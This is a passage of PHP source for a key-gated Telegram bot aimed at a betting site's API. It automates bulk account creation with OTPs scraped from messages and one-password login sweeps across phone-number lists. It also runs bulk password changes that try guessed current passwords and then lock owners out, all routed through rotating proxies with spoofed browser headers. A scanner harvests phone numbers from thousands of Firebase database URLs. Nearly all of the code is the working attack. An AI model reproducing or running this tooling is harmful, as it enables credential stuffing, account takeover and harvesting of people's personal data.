        $entry['expires_at'] = ($entry['duration_sec'] !== null) ? ($now + (int)$entry['duration_sec']) : null;
        $db[$code] = $entry;
        saveKeysDb($db);
    }

    return ['ok' => true, 'entry' => $entry];
}

function getUserActiveKey($uid) {
    if (isAdmin($uid)) {
        return ['key' => 'ADMIN-ACCESS', 'duration_label' => 'UNLIMITED', 'expires_at' => null, 'remaining' => 'UNLIMITED'];
    }
    $db = getKeysDb();
    $now = time();
    $changed = false;
    $activeKey = null;

    foreach ($db as $code => $entry) {
        if ((int)($entry['assigned_to'] ?? 0) === (int)$uid) {
            if ($entry['expires_at'] !== null && $now >= (int)$entry['expires_at']) {
                unset($db[$code]);
                $changed = true;
            } elseif (!empty($entry['active'])) {
                $activeKey = $entry;
                $activeKey['remaining'] = formatRemainingTime($entry['expires_at']);
            }
        }
    }
    if ($changed) saveKeysDb($db);
    return $activeKey;
}

function hasValidKey($uid) {
    if (isAdmin($uid)) return true;
    return getUserActiveKey($uid) !== null;
}

/* ================= KEYBOARDS ================= */

function keyRequiredKeyboard() {
    return [
        'keyboard' => [
            [['text' => math_font('ENTER KEY'), 'style' => 'success']],
        ],
        'resize_keyboard' => true,
    ];
}

function mainMenuKeyboard($uid = 0) {
    if (!isAdmin($uid) && !hasValidKey($uid)) {
        return keyRequiredKeyboard();
    }

    $rows = [
        [['text'=>math_font('FB MATCH'),'style'=>'success'], ['text'=>math_font('CHECK LOGIN'),'style'=>'primary']],
        [['text'=>math_font('CHANGE PASSWORD'),'style'=>'primary'], ['text'=>math_font('CREATE ACCOUNT'),'style'=>'primary']],
        [['text'=>math_font('AUTO MODE'),'style'=>'primary'], ['text'=>math_font('AD NEW PROXY'),'style'=>'success']],
        [['text'=>math_font('ACC'),'style'=>'primary'], ['text'=>math_font('EXPORT NUMBERS'),'style'=>'primary']],
        [['text'=>math_font('RESET'),'style'=>'danger'], ['text'=>math_font('ENTER KEY'),'style'=>'primary']],
        [['text'=>math_font('CANCEL'),'style'=>'danger']],
    ];
    if (isAdmin($uid)) {
        $rows[] = [
            ['text'=>math_font('GEN KEY'),'style'=>'success'],
            ['text'=>math_font('LIST KEYS'),'style'=>'primary'],
            ['text'=>math_font('DEL KEY'),'style'=>'danger'],
        ];
    }
    return ['keyboard'=>$rows, 'resize_keyboard'=>true];
}

function cancelKeyboard() {
    return ['keyboard'=>[[['text'=>math_font('CANCEL'),'style'=>'danger']]],'resize_keyboard'=>true];
}

function forceJoinKeyboard($channels) {
    $rows = [];
    foreach ($channels as $i => $ch)
        $rows[] = [['text'=>math_font('JOIN CHANNEL'),'url'=>$ch['invite_url'],'style'=>($i%2===0?'danger':'primary')]];
    $rows[] = [['text'=>math_font('CHECK MEMBERSHIP'),'callback_data'=>'check_membership','style'=>'success']];
    return ['inline_keyboard'=>$rows];
}

function getSettings() { return loadJson('settings.json', ['channels'=>[],'maintenance'=>false]); }
function getUsers(){ return loadJson('users.json', []); }
function saveUsers($u){ return saveJson('users.json', $u); }
function getStates(){ return loadJson('states.json', []); }
function saveStates($s){ return saveJson('states.json', $s); }
function getVerified(){ return loadJson('verified.json', []); }
function saveVerified($v){ return saveJson('verified.json', $v); }
function getState($uid){ $s = getStates(); return $s[$uid] ?? null; }
function setState($uid, $s){ $a = getStates(); $a[$uid] = $s; saveStates($a); }
function clearState($uid){ $a = getStates(); unset($a[$uid]); saveStates($a); }

function setVerified($uid, $v = true){
    $a = getVerified();
    if ($v) $a[$uid] = time(); else unset($a[$uid]);
    saveVerified($a);
}

function ensureUser($uid, $name = '', $username = '') {
    $u = getUsers();
    if (!isset($u[$uid])) {
        $u[$uid] = ['id'=>$uid,'name'=>$name,'username'=>$username,'joined_at'=>date('Y-m-d H:i:s')];
        saveUsers($u);
    } else {
        $changed = false;
        if ($name !== '' && ($u[$uid]['name'] ?? '') !== $name) { $u[$uid]['name'] = $name; $changed = true; }
        if ($username !== '' && ($u[$uid]['username'] ?? '') !== $username) { $u[$uid]['username'] = $username; $changed = true; }
        if ($changed) saveUsers($u);
    }
}

function getUser($uid){ $u = getUsers(); return $u[$uid] ?? null; }
function accountsFile($uid) { return DATA_DIR . '/accounts_' . $uid . '.txt'; }

function saveAccount($uid, $phone, $userId) {
    $line = $phone . "\n";
    file_put_contents(accountsFile($uid), $line, FILE_APPEND | LOCK_EX);
}

function getAccountCount($uid) {
    $f = accountsFile($uid);
    if (!file_exists($f)) return 0;
    return count(array_filter(file($f)));
}

function isPhoneRegistered($uid, $phone) {
    $f = accountsFile($uid);
    if (!file_exists($f)) return false;
    foreach (file($f) as $line) {
        if (trim($line) === $phone) return true;
    }
    return false;
}

function checkForceJoin($uid, $force = false) {
    if (isAdmin($uid)) return true;
    $v = getVerified(); $last = isset($v[$uid]) ? (is_numeric($v[$uid]) ? (int)$v[$uid] : 0) : 0;
    if (!$force && $last > 0 && (time() - $last) < JOIN_CACHE_TTL) return true;
    $channels = getSettings()['channels'] ?? [];
    if (empty($channels)) { setVerified($uid, true); return true; }

    $mh = curl_multi_init(); $hs = [];
    foreach ($channels as $i => $ch) {
        $c = curl_init(API_BASE . 'getChatMember');
        curl_setopt_array($c, [
            CURLOPT_RETURNTRANSFER=>true, CURLOPT_POST=>true,
            CURLOPT_POSTFIELDS=>json_encode(['chat_id'=>$ch['chat_id'],'user_id'=>$uid]),
            CURLOPT_HTTPHEADER=>['Content-Type: application/json'],
            CURLOPT_TIMEOUT=>4, CURLOPT_SSL_VERIFYPEER=>false,
        ]);
        curl_multi_add_handle($mh, $c); $hs[$i] = $c;
    }
    $active = null;
    do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);
    $ok = true;
    foreach ($hs as $c) {
        $res = json_decode((string)curl_multi_getcontent($c), true);
        curl_multi_remove_handle($mh, $c); curl_close($c);
        $st = $res['result']['status'] ?? '';
        if (empty($res['ok']) || !in_array($st, ['member','administrator','creator'])) $ok = false;
    }
    curl_multi_close($mh); setVerified($uid, $ok); return $ok;
}

function sendJoinPrompt($chat_id) {
    $channels = getSettings()['channels'] ?? [];
    send_premium($chat_id, [
        ['❌', null], [" CHANNEL MEMBERSHIP REQUIRED!\n\n", null],
        ['📢', null], [" PEHLE CHANNEL JOIN KAREIN, PHIR CHECK PAR CLICK KAREIN.", null],
    ], forceJoinKeyboard($channels));
}

function sendKeyRequiredPrompt($chat_id, $uid) {
    send_premium($chat_id, [
        ['🔑', null], [" ENTER KEY\n\n", null],
        [" BOT USE KARNE KE LIYE APNI ACCESS KEY DALEIN.", null],
    ], keyRequiredKeyboard());
}

function extractLotusOtp($body) {
    if (preg_match('/Your OTP is (\d{4,6})/i', $body, $m)) return $m[1];
    if (preg_match('/OTP[:\s]+(\d{4,6})/i', $body, $m)) return $m[1];
    if (preg_match('/\b(\d{4,6})\b.*(?:OTP|code|verify)/i', $body, $m)) return $m[1];
    if (preg_match('/(?:OTP|code|verify).*?\b(\d{4,6})\b/i', $body, $m)) return $m[1];
    return null;
}

function extractPhoneFromMsgs($msgs) {
    if (!is_array($msgs)) return null;
    $counts = [];
    foreach ($msgs as $msg) {
        if (!is_array($msg)) continue;
        $text = (string)($msg['body'] ?? $msg['message'] ?? $msg['text'] ?? '');
        if ($text === '') continue;
        if (preg_match_all('/\b(?:\+91|91|0)?([6-9]\d{9})\b/', $text, $m)) {
            foreach ($m[1] as $p) $counts[$p] = ($counts[$p] ?? 0) + 1;
        }
    }
    if (empty($counts)) return null;
    arsort($counts);
    return (string)array_key_first($counts);
}

function cleanPhone($raw) {
    $d = preg_replace('/\D/', '', (string)$raw);
    if (strlen($d) == 12 && substr($d, 0, 2) == '91') $d = substr($d, 2);
    elseif (strlen($d) == 11 && substr($d, 0, 1) == '0') $d = substr($d, 1);
    if (strlen($d) > 10) $d = substr($d, -10);
    if (strlen($d) == 10 && in_array($d[0], ['6','7','8','9'])) return $d;
    return null;
}

function extractPhonesFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    if (preg_match_all('/(?:\+91|91|0)?([6-9]\d{9})/', $text, $m)) {
        foreach ($m[1] as $raw) {
            $p = cleanPhone($raw);
            if ($p) $found[$p] = true;
        }
    }
    foreach (preg_split('/[\s,;|:\r\n]+/', $text) as $tok) {
        $p = cleanPhone($tok);
        if ($p) $found[$p] = true;
    }
    return array_keys($found);
}

function parseBulkPasswords($text, $maxItems = 10, $defaultPass = '') {
    $raw = trim((string)$text);
    if ($raw === '' || in_array(strtolower($raw), ['default', 'pass'])) {
        return $defaultPass !== '' ? [$defaultPass] : [];
    }
    $parts = preg_split('/[\r\n,]+/', $raw);
    $list = [];
    foreach ($parts as $p) {
        $p = trim($p);
        if ($p === '') continue;
        if (!in_array($p, $list, true)) {
            $list[] = $p;
            if (count($list) >= $maxItems) break;
        }
    }
    return $list;
}

function downloadTelegramFileContent($fileId) {
    $info = tg('getFile', ['file_id' => $fileId]);
    $filePath = $info['result']['file_path'] ?? '';
    if ($filePath === '') return null;

    $dlUrl = 'https://api.telegram.org/file/bot' . BOT_TOKEN . '/' . ltrim($filePath, '/');
    $ch = curl_init($dlUrl);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 30,
        CURLOPT_CONNECTTIMEOUT => 8,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    $content = curl_exec($ch);
    $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($code != 200 || $content === false || $content === '') return null;
    return (string)$content;
}

function extractPhonesFromFile($fileId) {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) return null;
    return extractPhonesFromText($content);
}

function browserHeaders($jsonBody = false) {
    $h = [
        'Accept: application/json, text/plain, */*',
        'Accept-Language: en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
        'Cache-Control: no-cache',
        'Pragma: no-cache',
        'User-Agent: Mozilla/5.0 (Linux; Android 13; SM-A5560) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        'sec-ch-ua: "Not-A.Brand";v="99", "Chromium";v="124"',
        'sec-ch-ua-mobile: ?1',
        'sec-ch-ua-platform: "Android"',
        'Origin: ' . SITE_REFER_URL,
        'Referer: ' . SITE_REFER_URL . '/',
    ];
    if ($jsonBody) {
        $h[] = 'Content-Type: application/json';
        $h[] = 'Authorization: Bearer null';
    }
    return $h;
}

function buildLotusSendOtpHandle($phone, $proxy = null) {
    $ch = curl_init(LOTUS_SEND_OTP);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode(['type' => 'registration','mobile' => $phone,'countrycode' => '91']),
        CURLOPT_HTTPHEADER => browserHeaders(true),
        CURLOPT_TIMEOUT => 10, CURLOPT_CONNECTTIMEOUT => 5, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function buildLotusRegisterHandle($phone, $otp, $password, $proxy = null) {
    $ch = curl_init(LOTUS_REGISTER);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'userid' => '', 'mobile' => $phone, 'password' => (string)$password,
            'otp' => (int)$otp, 'isDownLine' => false, 'refer_code' => null, 'country_code' => '91', 'affiliate_code' => null,
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true),
        CURLOPT_TIMEOUT => 10, CURLOPT_CONNECTTIMEOUT => 5, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function buildLotusLoginHandle($phone, $password, $cookieJar = null, $proxy = null) {
    $ch = curl_init(LOTUS_LOGIN);
    $opts = [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'userid' => (string)$phone,
            'type' => 'phone',
            'password' => (string)$password,
            'countrycode' => '91',
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true),
        CURLOPT_TIMEOUT => 12, CURLOPT_CONNECTTIMEOUT => 6, CURLOPT_SSL_VERIFYPEER => false,
    ];
    if ($cookieJar) {
        $opts[CURLOPT_COOKIEJAR] = $cookieJar;
        $opts[CURLOPT_COOKIEFILE] = $cookieJar;
    }
    curl_setopt_array($ch, $opts);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function extractAuthTokenFromJson($json, $depth = 0) {
    if (!is_array($json) || $depth > 5) return null;

    $tokenKeys = [
        'token', 'access_token', 'accesstoken', 'jwt',
        'auth_token', 'authtoken', 'session_token', 'sessiontoken', 'bearer_token'
    ];

    foreach ($json as $k => $v) {
        $lk = strtolower((string)$k);
        if (is_string($v) && trim($v) !== '' && in_array($lk, $tokenKeys, true)) {
            $clean = preg_replace('/^Bearer\s+/i', '', trim($v));
            if ($clean !== '') return $clean;
        }
    }

    foreach ($json as $v) {
        if (is_array($v)) {
            $found = extractAuthTokenFromJson($v, $depth + 1);
            if ($found !== null) return $found;
        }
    }

    return null;
}

function isLoginSuccessResponse($code, $rawBody, $json) {
    if ($code < 200 || $code >= 300 || !is_array($json)) return false;
    if (!empty($json['success']) || (!empty($json['status']) && in_array(strtolower((string)$json['status']), ['success', 'ok', 'true', '1']))) {
        return true;
    }
    if (!empty($json['token']) || !empty($json['access_token']) || !empty($json['data']['token']) || !empty($json['data']['userid']) || !empty($json['data']['user_id'])) {
        return true;
    }
    $msg = strtolower((string)($json['message'] ?? $json['msg'] ?? ''));
    if ($msg !== '' && (strpos($msg, 'login success') !== false || strpos($msg, 'logged in') !== false)) {
        return true;
    }
    return false;
}

function attemptChangePassword($phone, $bulkPasswords, $newPassword, $proxy = null) {
    $lastReason = 'LOGIN_FAIL';
    foreach ($bulkPasswords as $currPass) {
        $cookieFile = tempnam(sys_get_temp_dir(), 'l365_cj_');
        $chLogin = buildLotusLoginHandle($phone, $currPass, $cookieFile, $proxy);
        $rawLogin = curl_exec($chLogin);
        $codeLogin = (int)curl_getinfo($chLogin, CURLINFO_HTTP_CODE);
        $errLogin = curl_error($chLogin);
        curl_close($chLogin);

        $jsonLogin = json_decode((string)$rawLogin, true);
        if (!isLoginSuccessResponse($codeLogin, $rawLogin, $jsonLogin)) {
            $errMsg = '';
            if (is_array($jsonLogin)) {
                $errMsg = trim((string)($jsonLogin['message'] ?? $jsonLogin['msg'] ?? $jsonLogin['error'] ?? ''));
            } elseif (is_string($rawLogin) && trim($rawLogin) !== '') {
                $errMsg = trim(strip_tags($rawLogin));
            }
            $lastReason = ($errLogin !== '')
                ? ('LOGIN_CURL_ERR(' . $errLogin . ')')
                : ('LOGIN_HTTP_' . $codeLogin . ($errMsg !== '' ? ' | ' . preg_replace('/\s+/', ' ', $errMsg) : ' | LOGIN_FAILED'));
            @unlink($cookieFile);
            continue;
        }

        $token = extractAuthTokenFromJson($jsonLogin);
        $headers = browserHeaders(false);
        if ($token) {
            $headers[] = 'Authorization: Bearer ' . $token;
            $headers[] = 'x-access-token: ' . $token;
            $headers[] = 'token: ' . $token;
        }

        $chPass = curl_init(LOTUS_CHANGE_PASSWORD);
        $passOpts = [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => [
                'current_password' => (string)$currPass,
                'password' => (string)$newPassword,
                'confirm_password' => (string)$newPassword,
            ],
            CURLOPT_HTTPHEADER => $headers,
            CURLOPT_COOKIEFILE => $cookieFile,
            CURLOPT_COOKIEJAR => $cookieFile,
            CURLOPT_TIMEOUT => 12,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_SSL_VERIFYPEER => false,
        ];
        curl_setopt_array($chPass, $passOpts);
        applyProxyToCurl($chPass, $proxy);
        $rawPass = curl_exec($chPass);
        $codePass = (int)curl_getinfo($chPass, CURLINFO_HTTP_CODE);
        $errPass = curl_error($chPass);
        curl_close($chPass);
        @unlink($cookieFile);

        $jsonPass = json_decode((string)$rawPass, true);
        $msgPass = strtolower((string)($jsonPass['message'] ?? $jsonPass['msg'] ?? $jsonPass['error'] ?? ''));
        $okPass = ($codePass >= 200 && $codePass < 300) && (
            !empty($jsonPass['success'])
            || (!empty($jsonPass['status']) && in_array(strtolower((string)$jsonPass['status']), ['success', 'ok', 'true', '1']))
            || (strpos($msgPass, 'password') !== false && (strpos($msgPass, 'changed') !== false || strpos($msgPass, 'updated') !== false || strpos($msgPass, 'success') !== false))
        );

        if ($okPass) {
            return ['ok' => true, 'used_pass' => $currPass, 'reason' => 'OK', 'proxy' => $proxy];
        }
        $rawMsg = '';
        if (is_array($jsonPass)) {
            $rawMsg = trim((string)($jsonPass['message'] ?? $jsonPass['msg'] ?? $jsonPass['error'] ?? ''));
        } elseif (is_string($rawPass) && trim($rawPass) !== '') {
            $rawMsg = trim(strip_tags($rawPass));
        }
        $lastReason = ($errPass !== '')
            ? ('PASS_CURL_ERR(' . $errPass . ')')
            : ('PASS_HTTP_' . $codePass . ($rawMsg !== '' ? ' | ' . preg_replace('/\s+/', ' ', $rawMsg) : ' | CHANGE_PASS_FAILED'));
    }
    return ['ok' => false, 'used_pass' => null, 'reason' => $lastReason, 'proxy' => $proxy];
}

function runBulkChangePasswordScan($uid, $chat_id, $phones, $bulkPasswords, $newPassword) {
    $total = count($phones);
    $startTime = time();
    $changedList = [];
    $failedList = [];
    $checked = 0;
    $lastEdit = 0.0;

    $progMsg = send_premium($chat_id, [
        ['🔁', null], [" BULK PASSWORD CHANGING... [⏱ 00:00]\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL: $total\n", null],
        ['✅', null], [" CHANGED: 0\n", null],
        ['❌', null], [" FAILED: 0\n", null],
        ['📈', null], [" PROGRESS: 0/$total", null],
    ]);
    $progMsgId = $progMsg['result']['message_id'] ?? null;

    foreach (array_chunk($phones, 20) as $chunk) {
        $st = getState($uid);
        if (($st['cancelled'] ?? false)) break;

        foreach ($chunk as $phone) {
            $px = getNextProxyFromPool($checked);
            $ipLabel = formatProxyLabelForLog($px);
            $res = attemptChangePassword($phone, $bulkPasswords, $newPassword, $px);
            if (!empty($res['ok'])) {
                $changedList[] = $phone . ' | ' . $newPassword . ' | ' . $ipLabel;
                recordIdProxyLogin($uid, $phone, $px);
            } else {
                $failedList[] = $phone . ' | ' . $ipLabel . ' | ' . ($res['reason'] ?? 'FAILED');
            }
            $checked++;

            $nowF = microtime(true);
            if ($progMsgId && (($nowF - $lastEdit) >= PROGRESS_INTERVAL || $checked >= $total)) {
                $lastEdit = $nowF;
                $elapsed = max(0, time() - $startTime);
                $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);
                edit_premium($chat_id, $progMsgId, [
                    ['🔁', null], [" BULK PASSWORD CHANGING... [⏱ $timerStr]\n\n", null],
                    ["━━━━━━━━━━━━━━━━━━\n", null],
                    ['🌐', null], [" LAST IP: $ipLabel\n", null],
                    ['📊', null], [" TOTAL: $total\n", null],
                    ['✅', null], [" CHANGED: " . count($changedList) . "\n", null],
                    ['❌', null], [" FAILED: " . count($failedList) . "\n", null],
                    ['📈', null], [" PROGRESS: $checked/$total", null],
                ]);
            }
        }
    }

    if ($progMsgId) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $progMsgId]);
    }

    $chCount = count($changedList);
    $flCount = count($failedList);

    if ($chCount > 0) {
        $okFile = DATA_DIR . '/pass_changed_' . $uid . '_' . time() . '.txt';
        file_put_contents($okFile, implode("\n", $changedList) . "\n");
        sendDocument($chat_id, $okFile, "✅ <b>Password Changed Numbers ($chCount)</b>\nFormat: <code>number | password | ip</code>");
        @unlink($okFile);
    }

    if ($flCount > 0) {
        $failFile = DATA_DIR . '/pass_failed_' . $uid . '_' . time() . '.txt';
        file_put_contents($failFile, implode("\n", $failedList) . "\n");
        sendDocument($chat_id, $failFile, "❌ <b>Password Change Failed / Unlogin ($flCount)</b>\nFormat: <code>number | ip | reason</code>");
        @unlink($failFile);
    }

    send_premium($chat_id, [
        ['📋', null], [" BULK CHANGE PASSWORD COMPLETE!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL CHECKED: $checked/$total\n", null],
        ['✅', null], [" CHANGED: $chCount\n", null],
        ['❌', null], [" FAILED / UNLOGIN: $flCount\n", null],
        ['🔑', null], [" NEW PASSWORD: ", null], [$newPassword, null, 'code'],
        ["\n━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function runLiveLoginScan($uid, $chat_id, $phones, $password) {
    $total = count($phones);
    $startTime = time();
    $loggedIn = [];
    $unlogin = [];
    $checked = 0;
    $lastEdit = 0.0;

    $progMsg = send_premium($chat_id, [
        ['🔍', null], [" LIVE LOGIN SCANNING... [⏱ 00:00]\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL: $total\n", null],
        ['✅', null], [" LOGGED IN: 0\n", null],
        ['❌', null], [" UNLOGIN: 0\n", null],
        ['📈', null], [" PROGRESS: 0/$total", null],
    ]);
    $progMsgId = $progMsg['result']['message_id'] ?? null;

    foreach (array_chunk($phones, BATCH_SIZE) as $chunk) {
        $st = getState($uid);
        if (($st['cancelled'] ?? false)) break;

        $mh = curl_multi_init();
        $hs = [];
        $pxMap = [];
        foreach ($chunk as $idx => $phone) {
            $px = getNextProxyFromPool($checked + $idx);
            $pxMap[$idx] = $px;
            $hs[$idx] = buildLotusLoginHandle($phone, $password, null, $px);
            curl_multi_add_handle($mh, $hs[$idx]);
        }

        $active = null;
        do {
            $mrc = curl_multi_exec($mh, $active);
            if ($active) curl_multi_select($mh, 0.1);
        } while ($active && $mrc == CURLM_OK);

        $lastIpLabel = 'DIRECT';
        foreach ($hs as $idx => $ch) {
            $phone = $chunk[$idx];
            $pxUsed = $pxMap[$idx] ?? null;
            $ipLabel = formatProxyLabelForLog($pxUsed);
            $lastIpLabel = $ipLabel;
            $raw = curl_multi_getcontent($ch);
            $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
            $curlErr = curl_error($ch);
            curl_multi_remove_handle($mh, $ch);
            curl_close($ch);

            $json = json_decode((string)$raw, true);
            if (isLoginSuccessResponse($code, $raw, $json)) {
                $loggedIn[] = $phone . ' | ' . $password . ' | ' . $ipLabel;
                recordIdProxyLogin($uid, $phone, $pxUsed);
            } else {
                $apiMsg = '';
                if (is_array($json)) {
                    $apiMsg = trim((string)($json['message'] ?? $json['msg'] ?? $json['error'] ?? ''));
                }
                if ($apiMsg === '' && is_string($raw) && trim($raw) !== '' && $raw[0] !== '{' && $raw[0] !== '[') {
                    $apiMsg = trim(strip_tags($raw));
                }
                $reasonText = $curlErr !== ''
                    ? ('CURL_ERR(' . $curlErr . ')')
                    : ('HTTP_' . $code . ($apiMsg !== '' ? ' | ' . preg_replace('/\s+/', ' ', $apiMsg) : ' | LOGIN_FAILED'));
                $unlogin[] = $phone . ' | ' . $password . ' | ' . $ipLabel . ' | ' . $reasonText;
            }
            $checked++;
        }
        curl_multi_close($mh);

        $nowF = microtime(true);
        if ($progMsgId && (($nowF - $lastEdit) >= PROGRESS_INTERVAL || $checked >= $total)) {
            $lastEdit = $nowF;
            $elapsed = max(0, time() - $startTime);
            $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);
            edit_premium($chat_id, $progMsgId, [
                ['🔍', null], [" LIVE LOGIN SCANNING... [⏱ $timerStr]\n\n", null],
                ["━━━━━━━━━━━━━━━━━━\n", null],
                ['🌐', null], [" LAST IP: $lastIpLabel\n", null],
                ['📊', null], [" TOTAL: $total\n", null],
                ['✅', null], [" LOGGED IN: " . count($loggedIn) . "\n", null],
                ['❌', null], [" UNLOGIN: " . count($unlogin) . "\n", null],
                ['📈', null], [" PROGRESS: $checked/$total", null],
            ]);
        }
    }

    if ($progMsgId) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $progMsgId]);
    }

    $inCount = count($loggedIn);
    $outCount = count($unlogin);

    if ($inCount > 0) {
        $inFile = DATA_DIR . '/loggedin_' . $uid . '_' . time() . '.txt';
        file_put_contents($inFile, implode("\n", $loggedIn) . "\n");
        sendDocument($chat_id, $inFile, "✅ <b>Logged In Numbers ($inCount)</b>\nFormat: <code>number | password | ip</code>");
        @unlink($inFile);
    }

    if ($outCount > 0) {
        $outFile = DATA_DIR . '/unlogin_' . $uid . '_' . time() . '.txt';
        file_put_contents($outFile, implode("\n", $unlogin) . "\n");
        sendDocument($chat_id, $outFile, "❌ <b>Unlogin / Failed Numbers ($outCount)</b>\nFormat: <code>number | password | ip | reason</code>");
        @unlink($outFile);
    }

    send_premium($chat_id, [
        ['📋', null], [" LOGIN SCAN COMPLETE!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL CHECKED: $checked/$total\n", null],
        ['✅', null], [" LOGGED IN: $inCount\n", null],
        ['❌', null], [" UNLOGIN: $outCount\n", null],
        ['🔑', null], [" PASSWORD USED: ", null], [$password, null, 'code'],
        ["\n━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

/* ================= BULK NUMBERS VS 5K+ FIREBASE SCANNER (/fbcheck) ================= */

function handleFbCheckStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_fbcheck_numbers']);
    send_premium($chat_id, [
        ['🔥', null], [" BULK NUMBERS vs 5K+ FIREBASE LIVE SCANNER\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ["STEP 1: APNE BULK NUMBERS PASTE KAREIN YA .TXT FILE BHEJEIN.\n", null],
        ["STEP 2: USKE BAAD 5K+ FIREBASE URLs KI LIST YA .TXT FILE BHEJEIN.\n", null],
        ["STEP 3: BOT SABHI FIREBASE KO THOROUGH SCAN KARKE BATAYEGA KAUNSA NUMBER KIS FIREBASE ME HAI.\n\n", null],
        ['📱', null], [" SEND NUMBERS OR .TXT FILE:", null],
    ], cancelKeyboard());
}

function handleFbCheckNumbersInput($uid, $chat_id, $text) {
    $phones = extractPhonesFromText($text);
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' KOI VALID 10-DIGIT NUMBER NAHI MILA. RETRY YA FILE BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    setState($uid, ['step' => 'awaiting_fbcheck_firebases', 'phones' => $phones]);
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " NUMBERS LOADED!\n\n", null],
        ['🔥', null], [" AB FIREBASE URLs KI LIST PASTE KAREIN YA .TXT FILE BHEJEIN (5K+ SUPPORTED):", null],
    ], cancelKeyboard());
}

function handleFbCheckNumbersFileInput($uid, $chat_id, $fileId) {
    send_premium($chat_id, [['📄', null], [" READING NUMBERS FROM FILE...", null]]);
    $phones = extractPhonesFromFile($fileId);
    if ($phones === null) {
        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' FILE ME KOI VALID 10-DIGIT NUMBER NAHI MILA.', null]], cancelKeyboard());
        return;
    }
    setState($uid, ['step' => 'awaiting_fbcheck_firebases', 'phones' => $phones]);
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " NUMBERS FOUND IN FILE!\n\n", null],
        ['🔥', null], [" AB FIREBASE URLs KI LIST PASTE KAREIN YA .TXT FILE BHEJEIN (5K+ SUPPORTED):", null],
    ], cancelKeyboard());
}

function handleFbCheckFirebasesTextInput($uid, $chat_id, $text) {
    $state = getState($uid);
    $phones = $state['phones'] ?? [];
    if (empty($phones)) {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' SESSION EXPIRED. START AGAIN WITH /fbcheck.', null]], mainMenuKeyboard($uid));
        return;
    }
    $urls = extractFirebaseUrlsFromText($text);
    if (empty($urls)) {
        send_premium($chat_id, [['❌', null], [' KOI VALID FIREBASE URL NAHI MILA. LIST YA .TXT FILE BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    clearState($uid);
    runBulkNumbersFirebaseMatchScan($uid, $chat_id, $phones, $urls);
}

function handleFbCheckFirebasesFileInput($uid, $chat_id, $fileId) {
    $state = getState($uid);
    $phones = $state['phones'] ?? [];
    if (empty($phones)) {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' SESSION EXPIRED. START AGAIN WITH /fbcheck.', null]], mainMenuKeyboard($uid));
        return;
    }
    send_premium($chat_id, [['📄', null], [" READING FIREBASE URLs FROM FILE...", null]]);
    $urls = extractFirebaseUrlsFromFile($fileId);
    if ($urls === null) {
        send_premium($chat_id, [['❌', null], [' FIREBASE FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($urls)) {
        send_premium($chat_id, [['❌', null], [' FILE ME KOI VALID FIREBASE URL NAHI MILA.', null]], cancelKeyboard());
        return;
    }
    clearState($uid);
    runBulkNumbersFirebaseMatchScan($uid, $chat_id, $phones, $urls);
}

/**
 * Recursively collects candidate 10-digit phone numbers from arbitrary JSON structure
 */
function collectPhonesFromAnyData($data, &$outSet, $depth = 0) {
    if ($depth > 7 || $data === null) return;
    if (is_string($data) || is_numeric($data)) {
        $s = (string)$data;
        if (preg_match_all('/(?:\+91|91|0)?([6-9]\d{9})/', $s, $m)) {
            foreach ($m[1] as $raw) {
                $p = cleanPhone($raw);
                if ($p) $outSet[$p] = true;
            }
        }
        return;
    }
    if (!is_array($data)) return;
    foreach ($data as $k => $v) {
        if (is_string($k) || is_numeric($k)) {
            $pKey = cleanPhone((string)$k);
            if ($pKey) $outSet[$pKey] = true;
        }
